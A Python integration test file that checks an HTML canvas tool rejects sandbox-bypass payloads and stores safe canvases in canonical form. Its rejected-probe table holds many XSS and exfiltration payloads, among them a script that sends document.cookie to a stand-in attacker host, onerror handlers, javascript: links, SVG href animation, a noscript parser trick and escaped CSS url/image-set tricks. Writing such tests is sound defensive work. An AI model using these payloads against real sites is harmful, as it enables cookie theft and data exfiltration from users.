"""Integration contract for ``create_html_canvas`` and ``create_motion_html_canvas`` executed through ``Tool.run``.

Every case runs against a freshly provisioned, migrated and bootstrapped tenant database. The rejected payloads are
the 25 sandbox probes from the tool-review smoke run plus the bypasses confirmed in real Chromium (CSP displacement by
a ``<head>`` comment or a ``<header>`` without ``<head>``, escaped CSS ``url()``, ``image-set()``, SVG ``<set>``
href animation, and the ``<noscript>`` parser differential that executed script in the motion player). Each must
surface a typed, non-retryable ``VALIDATION_ERROR`` and leave no artifact row. Legitimate rich canvases must still be
stored, and what is stored is the validator's canonical serialization, never the supplied string.
"""

from __future__ import annotations

from collections.abc import AsyncIterator
import os
import re
from typing import Any
import uuid

import pytest
import pytest_asyncio

from framework.artifacts.html_safety import validate_html_canvas_document
from framework.artifacts.specs import ArtifactContentValidationError
from framework.bootstrap.tenant_bootstrap import bootstrap_tenant
from framework.database.base import ConversationPartData
from framework.database.connection import _tenant_database_registry, get_database, tenant_context
from framework.database.tenant_provisioning import TenantProvisioner
from framework.models.executable import Event, EventType
from framework.services.artifact_service import ArtifactService
from framework.services.conversation_service import ConversationService
from framework.tools.runtime_context import build_tool_runtime_context
from framework.utils.datetime_utils import utc_now_naive
from tests.utils.real_data_factory import RealTestDataFactory
from tools.internal.html_canvas import create_html_canvas, create_motion_html_canvas

pytestmark = [pytest.mark.integration, pytest.mark.database, pytest.mark.asyncio(loop_scope="module")]

_TENANT_PREFIX = "processing-test-html-canvas-"
_TOOLS = {"create_html_canvas": create_html_canvas, "create_motion_html_canvas": create_motion_html_canvas}
_HEAD = '<!doctype html><html><head><meta charset="utf-8"><style>body{font-family:sans-serif}</style></head>'
_MOTION_FRAME = '<main data-motion-canvas><section class="motion-frame" data-duration="3">Frame</section></main>'
_EXTERNAL = "https://attacker.example"


def _probe(body: str, *, head: str = _HEAD) -> str:
    return f"{head}<body><h1>Probe</h1>{body}</body></html>"


def _head_probe(head_extra: str) -> str:
    return _probe("", head=_HEAD.replace("<style>", f"{head_extra}<style>", 1))


_REJECTED: dict[str, tuple[str, str]] = {
    "canonical_html_too_large": (
        _probe("<pre>" + "&" * 110_000 + "</pre>"),
        "HTML exceeds the 512KB limit.",
    ),
    "deeply_nested_html": (
        _probe("<div>" * 2_000 + "Nested" + "</div>" * 2_000),
        "HTML nesting exceeds the 128-element limit.",
    ),
    # The 25 sandbox probes from the tool-review smoke run.
    "script_tag": (
        _probe(f"<script>fetch('{_EXTERNAL}/x?c='+document.cookie)</script>"),
        "Unsupported HTML tag <script>.",
    ),
    "svg_script": (_probe("<svg><script>alert(1)</script></svg>"), "Unsupported HTML tag <script>."),
    "inline_onerror": (
        _probe('<img src="data:image/png;base64,AAAA" onerror="alert(1)">'),
        "Inline event handlers are not supported: onerror.",
    ),
    "javascript_href": (
        _probe('<a href="javascript:alert(1)">x</a>'),
        "External or active URL is not supported in href.",
    ),
    "svg_animate_href_js": (
        _probe(
            '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="10" y="20">c</text></a></svg>'
        ),
        "External or active URL is not supported in href.",
    ),
    "svg_set_href_external": (
        _probe(f'<svg><image width="10" height="10"><set attributeName="href" to="{_EXTERNAL}/p.png"/></image></svg>'),
        "External or active URL is not supported in href.",
    ),
    "external_img": (_probe(f'<img src="{_EXTERNAL}/pixel.png">'), "External or active URL is not supported in src."),
    "external_stylesheet": (
        _head_probe(f'<link rel="stylesheet" href="{_EXTERNAL}/x.css">'),
        "Only Google Fonts stylesheet/preconnect links are supported.",
    ),
    "css_url_external": (
        _probe(f'<div style="background:url({_EXTERNAL}/p.png)">x</div>'),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "css_import": (_head_probe(f"<style>@import '{_EXTERNAL}/x.css';</style>"), "CSS @import is not supported."),
    "css_image_set_external": (
        _head_probe(f'<style>body{{background-image:image-set("{_EXTERNAL}/p.png" 1x)}}</style>'),
        "CSS image-set() is not supported.",
    ),
    "css_escaped_url": (
        _head_probe(f"<style>body{{background:u\\72l({_EXTERNAL}/p.png)}}</style>"),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "css_font_face_src_external": (
        _head_probe(f"<style>@font-face{{font-family:x;src:url({_EXTERNAL}/f.woff)}}</style>"),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "meta_refresh": (
        _head_probe(f'<meta http-equiv="refresh" content="0;url={_EXTERNAL}">'),
        "meta http-equiv is not supported in HTML canvas artifacts.",
    ),
    "base_tag": (_head_probe(f'<base href="{_EXTERNAL}/">'), "Unsupported HTML tag <base>."),
    "iframe_srcdoc": (_probe('<iframe srcdoc="<script>alert(1)</script>"></iframe>'), "Unsupported HTML tag <iframe>."),
    "object_embed": (_probe(f'<object data="{_EXTERNAL}/x.swf"></object>'), "Unsupported HTML tag <object>."),
    "form_tag": (_probe(f'<form action="{_EXTERNAL}"><button>go</button></form>'), "Unsupported HTML tag <form>."),
    "svg_use_external": (
        _probe(f'<svg><use href="{_EXTERNAL}/s.svg#a"/></svg>'),
        "External or active URL is not supported in href.",
    ),
    "video_source_external": (
        _probe(f'<video><source src="{_EXTERNAL}/v.mp4" type="video/mp4"></video>'),
        "External or active URL is not supported in src.",
    ),
    "noscript_parser_differential": (
        _probe('<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>'),
        "Unsupported HTML tag <noscript>.",
    ),
    "comment_head_csp_displacement": (
        f'<!-- <head> --><!doctype html><html><head><style>body{{background-image:image-set("{_EXTERNAL}/p.png" 1x)}}'
        "</style></head><body>hi</body></html>",
        "CSS image-set() is not supported.",
    ),
    "link_icon_googlefonts_host": (
        _head_probe('<link rel="icon" href="https://fonts.googleapis.com/favicon.ico">'),
        "Only Google Fonts stylesheet/preconnect links are supported.",
    ),
    "data_html_in_img": (
        _probe('<img src="data:text/html,<script>alert(1)</script>">'),
        "External or active URL is not supported in src.",
    ),
    "svg_data_image_with_script": (
        _probe(
            '<img src="data:image/svg+xml;base64,'
            'PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIG9ubG9hZD0nYWxlcnQoMSknLz4=">'
        ),
        "Inline event handlers are not supported: onload.",
    ),
    # Bypasses confirmed in headless Chromium against the SPA renderer.
    "displaced_escaped_url": (
        f"<!-- <head> --><!doctype html><html><head><style>body{{background:u\\72l({_EXTERNAL}/d.png)}}</style>"
        "</head><body>hi</body></html>",
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "displaced_svg_set_href": (
        '<!-- <head> --><!doctype html><html><head></head><body><svg><image width="10" height="10">'
        f'<set attributeName="href" to="{_EXTERNAL}/d.png"/></image></svg></body></html>',
        "External or active URL is not supported in href.",
    ),
    "header_no_head_displacement": (
        "<!doctype html><html><body><header>Hi</header>"
        f'<style>body{{background-image:image-set("{_EXTERNAL}/h.png" 1x)}}</style></body></html>',
        "CSS image-set() is not supported.",
    ),
    "motion_noscript_img_onerror": (
        _probe("<noscript><p title=\"</noscript><img src=x onerror='parent.postMessage(1,`*`)'>\"></p></noscript>"),
        "Unsupported HTML tag <noscript>.",
    ),
    # Variants of the same classes.
    "webkit_image_set": (
        _probe(f"<div style=\"background:-webkit-image-set('{_EXTERNAL}/w.png' 1x)\">x</div>"),
        "CSS image-set() is not supported.",
    ),
    "escaped_image_set": (
        _head_probe(f'<style>body{{background:\\69mage-set("{_EXTERNAL}/e.png" 1x)}}</style>'),
        "CSS image-set() is not supported.",
    ),
    "escaped_import": (_head_probe(f"<style>@\\69mport '{_EXTERNAL}/x.css';</style>"), "CSS @import is not supported."),
    "svg_set_xlink_href": (
        _probe(f'<svg><image><set attributeName="xlink:href" to="{_EXTERNAL}/x.png"/></image></svg>'),
        "External or active URL is not supported in xlink:href.",
    ),
    "svg_animate_values_list": (
        _probe('<svg><a><animate attributeName="HREF" values="#a; javascript:alert(1)"/></a></svg>'),
        "External or active URL is not supported in href.",
    ),
    "svg_presentation_fill_url": (
        _probe(f'<svg><rect fill="url({_EXTERNAL}/p.svg#g)"/></svg>'),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "body_background_attr": (
        f'{_HEAD}<body background="{_EXTERNAL}/bg.png"><h1>Probe</h1></body></html>',
        "External or active URL is not supported in background.",
    ),
    "svg_style_mxss": (
        _probe("<svg><style>&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;</style></svg>"),
        "Style blocks may not contain '<'.",
    ),
}

_TEXTURE = (
    "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='8' height='8'%3E"
    "%3Ccircle cx='4' cy='4' r='1' fill='%23cbd5e1'/%3E%3C/svg%3E"
)
_PNG = (
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5E"
    "rkJggg=="
)
_RICH_STATIC = """<!-- palette notes: <head> anchors the renderer CSP -->
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;700&display=swap">
  <style>
    :root { --ink: #102a43; --accent: #0f766e; }
    body { margin: 0; font-family: Inter, Arial, sans-serif; color: var(--ink);
      background: linear-gradient(135deg, #f0fdfa 0%, #fef3c7 100%); }
    .texture { background-image: url("__TEXTURE__"); }
    .badge::before { content: "\\2014  "; }
    .bar { fill: url(#bar-fill); }
    @media (prefers-reduced-motion: reduce) { * { animation: none !important; } }
  </style>
</head>
<body>
  <header class="texture"><h1>Renewal Snapshot &amp; Outlook</h1></header>
  <img alt="logo" width="24" height="24" src="__PNG__">
  <svg viewBox="0 0 200 100" role="img" aria-label="Quarterly revenue" xmlns:xlink="http://www.w3.org/1999/xlink">
    <defs>
      <linearGradient id="bar-fill" x1="0" x2="0" y1="0" y2="1">
        <stop offset="0" stop-color="#14b8a6"/><stop offset="1" stop-color="#0f766e"/>
      </linearGradient>
    </defs>
    <rect class="bar" x="10" y="40" width="30" height="60">
      <animate attributeName="height" values="0;60" dur="1s"/>
    </rect>
    <rect x="50" y="20" width="30" height="80" fill="url(#bar-fill)"/>
    <use href="#bar-fill"/>
    <image xlink:href="data:image/png;base64,iVBORw0KGgo=" width="8" height="8"/>
    <text x="10" y="95">Q1 &lt; Q2</text>
  </svg>
  <table><tr><th>Region</th><td>EMEA</td></tr></table>
  <a href="#top">Back to top</a>
</body>
</html>""".replace("__TEXTURE__", _TEXTURE).replace("__PNG__", _PNG)

_RICH_MOTION = """<!doctype html>
<html>
<head>
  <style>
    [data-motion-canvas] { position: relative; aspect-ratio: 16 / 9;
      background: radial-gradient(circle at 20% 20%, #1e293b, #020617); color: #f8fafc; }
    .motion-frame { position: absolute; inset: 0; opacity: 0; }
    .motion-frame[data-active="true"] { opacity: 1; }
    .motion-frame[data-active="true"] .reveal { animation: lift-in 600ms ease both; }
    .route { fill: none; stroke: currentColor; stroke-dasharray: 720; stroke-dashoffset: 720; }
    .motion-frame[data-active="true"] .route { animation: draw-route 1800ms ease-out both; }
    @keyframes lift-in { from { opacity: 0; transform: translateY(16px); } to { opacity: 1; transform: none; } }
    @keyframes draw-route { to { stroke-dashoffset: 0; } }
    @media (prefers-reduced-motion: reduce) { .reveal, .route { animation: none; } }
  </style>
</head>
<body>
  <main data-motion-canvas data-aspect-ratio="16:9">
    <section class="motion-frame" data-duration="4"><h1 class="reveal">Pipeline grew 38%</h1></section>
    <section class="motion-frame" data-duration="5.5">
      <svg viewBox="0 0 640 280" role="img" aria-label="Expansion path">
        <path class="route" d="M60 220 C180 80 320 250 460 90 S580 120 600 60"/>
        <circle cx="60" cy="220" r="8">
          <animate attributeName="r" values="6;10;6" dur="2s" repeatCount="indefinite"/>
        </circle>
      </svg>
    </section>
  </main>
</body>
</html>"""


@pytest_asyncio.fixture(scope="module", loop_scope="module")
async def tenant() -> AsyncIterator[str]:
    """Provision, migrate, and bootstrap one disposable tenant database."""
    if not os.getenv("DATABASE_URL"):
        pytest.fail("html canvas integration tests require DATABASE_URL for a disposable tenant database")
    provisioner = TenantProvisioner()
    name = f"{_TENANT_PREFIX}{uuid.uuid4().hex[:12]}"
    created = False
    try:
        created = await provisioner.create_database(name)
        if not created:
            raise RuntimeError(f"Disposable tenant database already exists: {name}")
        await provisioner.run_migrations(name)
        async with tenant_context(name):
            result = await bootstrap_tenant(await get_database())
        assert result.errors == []
        yield name
    finally:
        if created:
            entry = _tenant_database_registry.detach_for_testing(name)
            if entry is not None:
                await entry.close()
            await provisioner.deprovision_tenant(name, force=True, deprovision_s3_bucket=False)


@pytest_asyncio.fixture(loop_scope="module")
async def conversation(tenant: str) -> AsyncIterator[tuple[str, str]]:
    """A real conversation with the agent message part the tool attributes its artifact to."""
    async with tenant_context(tenant):
        conv = await ConversationService.create_conversation(title="html canvas integration")
        message_id = RealTestDataFactory.create_unique_id("msg")
        await (await get_database()).create_conversation_part(
            ConversationPartData(
                id=message_id,
                conversation_id=conv.id,
                part_type="agent_text",
                seq=1,
                call_id=RealTestDataFactory.create_unique_id("root"),
                content="designing a canvas",
                started_at=utc_now_naive(),
            )
        )
    try:
        yield conv.id, message_id
    finally:
        async with tenant_context(tenant):
            await ConversationService.delete_conversation(conv.id)


async def _run(tenant: str, conversation: tuple[str, str], tool_name: str, arguments: dict[str, Any]) -> list[Event]:
    conversation_id, message_id = conversation
    async with tenant_context(tenant):
        runtime = build_tool_runtime_context(
            call_id=RealTestDataFactory.create_unique_id("html-canvas-call"),
            conversation_id=conversation_id,
            message_id=message_id,
            tenant_id=tenant,
            agent_id="MainAgent",
        )
        return [event async for event in _TOOLS[tool_name].get().run(arguments, runtime=runtime)]


async def _artifacts(tenant: str, conversation_id: str) -> list[Any]:
    async with tenant_context(tenant):
        return await ArtifactService.get_artifacts_by_conversation(conversation_id)


def _motion(html: str) -> str:
    return html.replace("</body>", f"{_MOTION_FRAME}</body>", 1)


def _assert_csp_anchor_is_real_head(stored_html: str) -> None:
    """The SPA injects its CSP after the first ``<head...>`` match; that match must open the document head."""
    match = re.search(r"<head[^>]*>", stored_html, re.IGNORECASE)
    assert match is not None
    assert re.fullmatch(r"<!DOCTYPE html><html(?: [^<>]*)?>", stored_html[: match.start()])
    assert match.group(0) == "<head>"


@pytest.mark.parametrize("tool_name", sorted(_TOOLS))
@pytest.mark.parametrize("probe", sorted(_REJECTED))
async def test_unsafe_canvas_is_rejected_before_any_artifact_row_exists(
    tenant: str, conversation: tuple[str, str], tool_name: str, probe: str
) -> None:
    """Fails when a sandbox-bypass payload is stored, is not a typed VALIDATION_ERROR, or leaves an artifact row."""
    html, violation = _REJECTED[probe]
    supplied = _motion(html) if tool_name == "create_motion_html_canvas" else html

    events = await _run(tenant, conversation, tool_name, {"brief": "probe", "html": supplied})

    errors = [event.content for event in events if event.type == EventType.ERROR]
    assert len(errors) == 1
    assert (errors[0]["error_type"], errors[0]["retryable"]) == ("VALIDATION_ERROR", False)
    assert errors[0]["error_message"].startswith(f"HTML canvas validation failed: {violation} ")
    assert not [event for event in events if event.type == EventType.DELTA]
    assert await _artifacts(tenant, conversation[0]) == []


@pytest.mark.parametrize(
    ("tool_name", "html", "expected_markers"),
    [
        (
            "create_html_canvas",
            _RICH_STATIC,
            [
                "linear-gradient(135deg",
                'url("data:image/svg+xml,',
                'src="data:image/png;base64,',
                '<linearGradient id="bar-fill"',
                'fill="url(#bar-fill)"',
                '<animate attributeName="height" values="0;60" dur="1s" />',
                '<image xlink:href="data:image/png;base64,iVBORw0KGgo="',
                "Q1 &lt; Q2",
                'href="https://fonts.googleapis.com/css2?family=Inter:wght@400;700&amp;display=swap"',
            ],
        ),
        (
            "create_motion_html_canvas",
            _RICH_MOTION,
            ["radial-gradient(", "@keyframes draw-route", 'class="motion-frame" data-duration="5.5"', "repeatCount"],
        ),
        (
            "create_html_canvas",
            _probe("<pre>" + "&" * 100_000 + "</pre>"),
            ["<pre>", "&amp;" * 100_000],
        ),
    ],
)
async def test_rich_canvas_is_stored_as_canonical_html(
    tenant: str, conversation: tuple[str, str], tool_name: str, html: str, expected_markers: list[str]
) -> None:
    """Fails when legitimate gradients, data: images, SVG charts or CSS animation are rejected or stored raw."""
    events = await _run(tenant, conversation, tool_name, {"brief": "Quarterly canvas", "html": html, "title": "Q3"})

    assert [event.content for event in events if event.type == EventType.ERROR] == []
    results = [
        event.content
        for event in events
        if event.type == EventType.DELTA and isinstance(event.content, dict) and "artifact_ids" in event.content
    ]
    assert len(results) == 1
    (artifact,) = await _artifacts(tenant, conversation[0])
    assert results[0]["artifact_ids"] == [artifact.id]
    assert artifact.state["stream_status"] == "complete"

    stored = artifact.content["html"]
    assert stored == validate_html_canvas_document(html, require_motion=tool_name == "create_motion_html_canvas").html
    assert validate_html_canvas_document(stored).html == stored
    assert "<!--" not in stored
    _assert_csp_anchor_is_real_head(stored)
    for marker in expected_markers:
        assert marker in stored
    if tool_name == "create_motion_html_canvas":
        assert (artifact.content["frame_count"], artifact.content["duration_seconds"]) == (2, 9.5)
        assert (results[0]["frame_count"], results[0]["duration_seconds"]) == (2, 9.5)


async def test_header_without_head_is_stored_with_a_real_head_first(tenant: str, conversation: tuple[str, str]) -> None:
    """Fails when a document whose first ``<head`` match is ``<header>`` is stored without a leading real head."""
    html = "<!doctype html><html><body><header>Account plan</header><p>Ready.</p></body></html>"

    events = await _run(tenant, conversation, "create_html_canvas", {"brief": "plan", "html": html})

    assert [event.content for event in events if event.type == EventType.ERROR] == []
    (artifact,) = await _artifacts(tenant, conversation[0])
    assert artifact.content["html"] == (
        "<!DOCTYPE html><html><head></head><body><header>Account plan</header><p>Ready.</p></body></html>"
    )


async def test_agent_emitted_canvas_persistence_applies_the_same_contract(
    tenant: str, conversation: tuple[str, str]
) -> None:
    """Fails when artifact persistence outside the tools stores unsafe or non-canonical canvas HTML."""
    conversation_id, message_id = conversation
    async with tenant_context(tenant):
        with pytest.raises(ArtifactContentValidationError) as rejected:
            await ArtifactService.create_artifact(
                conversation_id=conversation_id,
                artifact_type="motion_html_canvas",
                content={
                    "title": "x",
                    "html": _motion(_REJECTED["motion_noscript_img_onerror"][0]),
                    "duration_seconds": 3,
                    "frame_count": 1,
                },
                created_by_part_id=message_id,
            )
        artifact = await ArtifactService.create_artifact(
            conversation_id=conversation_id,
            artifact_type="html_canvas",
            content={"title": "Snapshot", "html": "<!-- <head> --><p>Snapshot</p>"},
            created_by_part_id=message_id,
        )
    assert [(error["loc"], error["msg"]) for error in rejected.value.errors] == [
        (("html",), "Unsupported HTML tag <noscript>.")
    ]
    assert artifact.content["html"] == "<!DOCTYPE html><html><head></head><body><p>Snapshot</p></body></html>"
    assert [stored.id for stored in await _artifacts(tenant, conversation_id)] == [artifact.id]
